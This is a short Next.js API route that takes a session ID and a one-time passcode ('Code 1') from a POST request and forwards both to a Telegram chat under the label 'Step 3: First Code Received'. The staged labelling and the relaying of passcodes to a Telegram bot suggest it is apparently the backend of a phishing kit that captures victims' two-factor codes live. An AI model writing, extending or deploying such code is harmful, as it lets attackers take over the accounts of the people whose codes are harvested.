import { NextResponse } from 'next/server';
import { sendTelegramMessage } from '@/lib/telegram';

export async function POST(request: Request) {
  try {
    const { sessionId, otp1 } = await request.json();

    await sendTelegramMessage(
      `🟠 *Step 3: First Code Received*\n\n` +
      `🆔 Session: \`${sessionId}\`\n` +
      `🔢 Code 1: \`${otp1}\``
    );

    return NextResponse.json({ success: true });
  } catch {
    return NextResponse.json({ success: false }, { status: 400 });
  }
}
